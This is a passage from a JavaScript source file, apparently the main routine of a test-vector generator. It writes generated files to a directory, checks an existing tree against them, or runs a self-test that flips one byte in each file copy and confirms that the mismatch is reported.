  const dir = dirArg ? dirArg.slice("--dir=".length) : DEFAULT_DIR;
  const mode = args.includes("--self-test") ? "self-test" : args.includes("--check") ? "check" : "write";
  const generated = await buildAll();
  if (failures.length > 0) {
    for (const f of failures) process.stderr.write(`self-check failed: ${f}\n`);
    process.exit(2);
  }
  if (mode === "write") {
    for (const [name, text] of Object.entries(generated)) {
      mkdirSync(dirname(join(dir, name)), { recursive: true });
      writeFileSync(join(dir, name), text);
    }
    process.stdout.write(`wrote ${Object.keys(generated).length} files to ${dir}\n`);
    return;
  }
  const problems = compare(dir, generated);
  if (mode === "check") {
    for (const p of problems) process.stderr.write(`${p}\n`);
    process.stdout.write(problems.length === 0 ? `check: ${Object.keys(generated).length} files match\n` : `check: ${problems.length} problem(s)\n`);
    process.exit(problems.length === 0 ? 0 : 1);
  }
  // self-test: the tree must match, and one flipped byte in any file must be reported for that file.
  if (problems.length > 0) {
    for (const p of problems) process.stderr.write(`${p}\n`);
    process.exit(1);
  }
  const tmp = mkdtempSync(join(tmpdir(), "pp-vectors-"));
  try {
    let bad = 0;
    for (const name of Object.keys(generated)) {
      const copy = join(tmp, "t");
      rmSync(copy, { recursive: true, force: true });
      cpSync(dir, copy, { recursive: true, filter: (src) => relative(dir, src) !== "gen" });
      const p = join(copy, name);
      const buf = readFileSync(p);
      const at = Math.floor(buf.length / 2);
      buf[at] ^= 0x01;
      writeFileSync(p, buf);
      const found = compare(copy, generated);
      if (!(found.length >= 1 && found.every((f) => f.startsWith(`${name}:`)))) {
        bad++;
        process.stderr.write(`self-test: flipping a byte in ${name} gave ${JSON.stringify(found)}\n`);
      }
    }
    process.stdout.write(bad === 0 ? `self-test: ${Object.keys(generated).length} files, every flipped byte reported\n` : `self-test: ${bad} failure(s)\n`);
    process.exit(bad === 0 ? 0 : 1);
  } finally {
    rmSync(tmp, { recursive: true, force: true });
  }
}

await main();
